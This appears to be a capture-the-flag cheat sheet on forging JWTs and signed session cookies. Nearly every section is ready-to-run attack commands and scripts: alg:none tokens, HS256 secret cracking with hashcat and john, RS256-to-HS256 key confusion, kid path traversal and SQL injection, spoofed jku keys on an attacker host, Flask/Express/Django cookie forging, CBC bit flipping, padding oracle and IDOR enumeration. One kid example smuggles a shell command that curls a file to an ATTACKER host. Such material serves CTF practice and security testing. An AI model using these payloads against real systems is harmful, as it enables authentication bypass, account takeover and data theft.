---
title: JWT attacks, signed cookies and session forging
category: web
tags: [jwt, json web token, alg none, hs256, rs256, algorithm confusion, kid injection, jku, x5u, jwk, jwt_tool, hashcat 16500, flask session, flask-unsign, itsdangerous, secret_key, express cookie-session, cookie tampering, session fixation, idor]
sources: [https://github.com/ticarpi/jwt_tool/wiki/Using-jwt_tool, https://portswigger.net/web-security/jwt, https://portswigger.net/web-security/jwt/algorithm-confusion, https://github.com/Paradoxis/Flask-Unsign, https://book.hacktricks.wiki/en/pentesting-web/hacking-jwt-json-web-tokens.html, https://hashcat.net/wiki/doku.php?id=example_hashes, https://github.com/wallarm/jwt-secrets]
---
# JWT attacks, signed cookies and session forging

## Recognize and decode a JWT
**When you see:** Cookie/header value starting `eyJ` with two dots (`xxxxx.yyyyy.zzzzz`), `Authorization: Bearer eyJ...`, picoCTF "JAuth"/"JaWT Scratchpad".
**Try:** Decode header and payload (base64url). Note `alg`, `kid`, `jku`, `x5u`, `jwk` header fields and claims like `role`, `admin`, `user`, `sub`, `exp`.
```bash
python3 jwt_tool.py <JWT>                          # decode + overview
echo '<payload_part>' | tr '_-' '/+' | base64 -d 2>/dev/null; echo
python3 -c "import jwt;t='<JWT>';print(jwt.get_unverified_header(t),jwt.decode(t,options={'verify_signature':False}))"
```
**Pitfalls:** base64url has no padding - add `=` until length % 4 == 0 before `base64 -d`. A token with 5 parts is JWE (encrypted), different attacks.
**Sources:** https://github.com/ticarpi/jwt_tool/wiki/Using-jwt_tool

## alg:none / unverified signature
**When you see:** Server uses `jwt.decode` without verifying, or a library that accepts `none` (old node-jsonwebtoken, PyJWT < 1.5 with no algorithms list, custom code).
**Try:** Change claims, set `alg` to `none` (also `None`, `NONE`, `nOnE`), drop the signature but keep the trailing dot. Also try simply editing the payload and keeping the old signature (no verification at all).
```bash
python3 jwt_tool.py <JWT> -X a                     # generates none/None/NONE/nOnE variants
python3 jwt_tool.py <JWT> -T                       # interactive tamper of claims
# manual
h=$(printf '{"alg":"none","typ":"JWT"}' | base64 | tr -d '=\n' | tr '/+' '_-')
p=$(printf '{"user":"admin","role":"admin"}' | base64 | tr -d '=\n' | tr '/+' '_-')
echo "$h.$p."
```
**Pitfalls:** Trailing `.` must remain. Some libraries reject empty signature but accept any signature when `alg` is `none`.
**Sources:** https://portswigger.net/web-security/jwt, https://github.com/ticarpi/jwt_tool

## Cracking a weak HS256 secret (hashcat / jwt_tool / john)
**When you see:** `alg: HS256/HS384/HS512`, CTF-generated app, hint "weak", "secret", "rockyou".
**Try:** Crack offline, then re-sign with modified claims.
```bash
hashcat -m 16500 -a 0 jwt.txt /usr/share/wordlists/rockyou.txt
hashcat -m 16500 jwt.txt jwt.secrets.list            # wallarm/jwt-secrets list of common JWT keys
john jwt.txt --wordlist=rockyou.txt --format=HMAC-SHA256
python3 jwt_tool.py <JWT> -C -d /usr/share/wordlists/rockyou.txt
# re-sign
python3 jwt_tool.py <JWT> -T -S hs256 -p 'secret123'
python3 -c "import jwt;print(jwt.encode({'user':'admin'},'secret123',algorithm='HS256'))"
```
**Pitfalls:** Check the source/`.env`/git history for the secret before cracking. Some apps use the secret as bytes from base64 - try decoding.
**Sources:** https://hashcat.net/wiki/doku.php?id=example_hashes, https://github.com/wallarm/jwt-secrets

## Algorithm confusion RS256 -> HS256 (key confusion)
**When you see:** `alg: RS256`/`ES256` and the public key is available (`/jwks.json`, `/.well-known/jwks.json`, `/public.pem`, in source, in TLS cert) and the server verifies using `verify(token, publicKey)` without pinning the algorithm.
**Try:** Sign an HS256 token using the exact PEM bytes of the public key as the HMAC secret.
```bash
curl -s http://target/.well-known/jwks.json      # or /jwks.json, /api/keys
python3 jwt_tool.py <JWT> -X k -pk public.pem
# manual (PyJWT refuses PEM as HMAC key; use raw hmac)
python3 - <<'EOF'
import hmac,hashlib,base64,json
b=lambda x:base64.urlsafe_b64encode(x).rstrip(b'=')
key=open('public.pem','rb').read()           # try with and without trailing newline
h=b(json.dumps({"alg":"HS256","typ":"JWT"}).encode()); p=b(json.dumps({"user":"admin"}).encode())
s=b(hmac.new(key,h+b'.'+p,hashlib.sha256).digest()); print((h+b'.'+p+b'.'+s).decode())
EOF
# No public key exposed? Derive it from two signed tokens:
docker run --rm -it portswigger/sig2n <JWT1> <JWT2>     # rsa_sign2n, outputs candidate PEMs + tampered tokens
```
**Pitfalls:** The PEM formatting must match exactly what the server loads (PKCS#1 `BEGIN RSA PUBLIC KEY` vs X.509 `BEGIN PUBLIC KEY`, trailing newline). Convert JWK -> PEM with jwt_tool or `python-jose`.
**Sources:** https://portswigger.net/web-security/jwt/algorithm-confusion, https://github.com/silentsignal/rsa_sign2n

## kid header injection (path traversal, SQLi, command injection)
**When you see:** Header contains `"kid": "key1"` or a file path; server loads the key based on `kid`.
**Try:** Point `kid` to a file with known contents and sign with that content; or SQL-inject the key lookup to return a value you choose.
```bash
# Path traversal to /dev/null -> key is empty string
python3 jwt_tool.py <JWT> -I -hc kid -hv "../../../../../../dev/null" -S hs256 -p ""
# Known file: /proc/sys/kernel/randomize_va_space contains "2\n"; static files like /app/static/style.css also work
# SQLi in kid: key becomes 'pwned'
python3 jwt_tool.py <JWT> -I -hc kid -hv "x' UNION SELECT 'pwned'-- -" -S hs256 -p "pwned"
# Command injection if kid is passed to a shell (old Ruby/Node examples)
"kid": "key1|curl http://ATTACKER/$(cat /flag)"
```
**Pitfalls:** Some libraries refuse an empty HMAC key; PyJWT accepts it, so use a file with content instead. Match the newline at end of file.
**Sources:** https://portswigger.net/web-security/jwt, https://book.hacktricks.wiki/en/pentesting-web/hacking-jwt-json-web-tokens.html

## jwk / jku / x5u header injection (self-signed key)
**When you see:** Server reads the verification key from the token header (`jwk` embedded, or `jku`/`x5u` URL).
**Try:** Generate your own RSA key, embed its public half (or host a JWKS) and sign with the private half.
```bash
python3 jwt_tool.py <JWT> -X i                                   # embed jwk
python3 jwt_tool.py <JWT> -X s -ju http://ATTACKER/jwks.json     # spoof jku; jwt_tool writes jwttool_custom_jwks.json to host
python3 -m http.server 80
# If jku is allowlisted to the target domain, chain with an open redirect or file upload on that domain:
"jku": "http://target/redirect?url=http://ATTACKER/jwks.json"
```
**Pitfalls:** Needs outbound access from the challenge server to your host (use a public tunnel only if rules allow). Burp's JWT Editor extension does this point-and-click.
**Sources:** https://portswigger.net/web-security/jwt

## Flask session cookie decode / brute force / forge (flask-unsign)
**When you see:** Cookie `session=eyJ...` with three dot-separated parts (payload.timestamp.signature), Flask/Werkzeug server, picoCTF "Most Cookies".
**Try:** Decode, brute force the `SECRET_KEY`, forge a modified session.
```bash
pip install flask-unsign[wordlist]
flask-unsign --decode --cookie 'eyJ1c2VyIjoiZ3Vlc3QifQ.Z...'
flask-unsign --decode --server 'http://target/login'
flask-unsign --unsign --cookie 'eyJ...' --wordlist /usr/share/wordlists/rockyou.txt --no-literal-eval
flask-unsign --unsign --cookie 'eyJ...'                          # built-in wordlist
flask-unsign --sign --cookie "{'user': 'admin', 'logged_in': True}" --secret 'CHANGEME'
# candidate list from challenge (e.g. cookie names list in source):
flask-unsign --unsign --cookie 'eyJ...' --wordlist names.txt --no-literal-eval
```
**Pitfalls:** A leading `.` on the cookie means zlib-compressed payload (flask-unsign handles it). Keep claim types exact (True vs "true", int vs str). Secret sources: SSTI `{{config}}`, LFI of `app.py`/`.env`/`/proc/self/environ`, git history. Use `--legacy` for very old itsdangerous.
**Sources:** https://github.com/Paradoxis/Flask-Unsign

## Other framework signed cookies (Express, Django, Rails, Laravel)
**When you see:** `connect.sid=s%3A...` (express-session), `session` + `session.sig` (cookie-session/Keygrip), `sessionid` + Django, `_app_session` (Rails), `laravel_session` + `XSRF-TOKEN`.
**Try:** Find the secret (source, `.env`, default values), then re-sign.
```bash
# cookie-session (Keygrip, HMAC-SHA1 of "name=value", base64url)
node -e "const K=require('keygrip');const k=new K(['SECRET']);const v=Buffer.from(JSON.stringify({user:'admin'})).toString('base64');console.log('session='+v+'; session.sig='+k.sign('session='+v))"
# Django: signed cookie (django.core.signing) needs SECRET_KEY; PickleSerializer sessions -> RCE
python3 -c "from django.core import signing;print(signing.dumps({'user':'admin'},key='SECRET',salt='django.contrib.sessions.backends.signed_cookies',compress=True))"
# Laravel: APP_KEY leak -> decrypt/encrypt cookies, unserialize RCE (phpggc Laravel/RCE chains)
```
**Pitfalls:** Default secrets show up in CTFs: `secret`, `keyboard cat` (express-session docs), `changeme`, `supersecret`, `dev`. Rails `secret_key_base` + Marshal cookies = RCE on old versions.
**Sources:** https://book.hacktricks.wiki/en/pentesting-web/hacking-jwt-json-web-tokens.html, https://github.com/Paradoxis/Flask-Unsign

## Unsigned / weakly encoded cookies and session logic flaws
**When you see:** Cookie is plain base64/hex/JSON/serialized PHP, or ECB/CBC encrypted blob that changes predictably with input.
**Try:** Decode and edit; for CBC encrypted cookies try bit-flipping; for ECB try block cut-and-paste.
```bash
echo 'Tzo0OiJVc2VyIjox...' | base64 -d          # PHP serialized O:4:"User" -> see php-tricks.md / deserialization.md
# CBC bit flip: flip byte i of block n-1 to change byte i of block n: c[i] ^= ord(old) ^ ord(new)
# Padding oracle (different error for bad padding): padbuster http://target/ <cookie> 16 -cookies auth=<cookie> -encoding 0
```
**Pitfalls:** picoCTF "More Cookies" was CBC bit flipping; "Power Cookie" was `isAdmin=1`. Also test logging in as `admin ` (trailing space) or `Admin` - case/whitespace normalization issues in registration.
**Sources:** https://book.hacktricks.wiki/en/crypto-and-stego/cipher-block-chaining-cbc-mac-priv.html, https://github.com/AonCyberLabs/PadBuster

## IDOR and broken access control
**When you see:** URLs/APIs with IDs (`/api/user/5`, `/invoice?id=1001`, `/download?file=report_5.pdf`), UUIDs leaked in other responses, role fields in JSON responses.
**Try:** Change IDs (0, 1, -1, other users), try other HTTP methods, add `role`/`isAdmin` fields to update requests (mass assignment), request the admin's object directly.
```bash
for i in $(seq 0 50); do echo "$i $(curl -s -b "$C" http://target/api/notes/$i | head -c 120)"; done
curl -s -X PUT http://target/api/users/me -H 'Content-Type: application/json' -d '{"username":"me","role":"admin","isAdmin":true}'
ffuf -u http://target/api/users/FUZZ -w <(seq 0 1000) -b "$C" -fc 403,404
```
**Pitfalls:** ID 0 or 1 is often the admin. Encoded IDs (base64, md5 of number) are still guessable - hash candidates yourself. Check GraphQL for node IDs too.
**Sources:** https://portswigger.net/web-security/access-control/idor
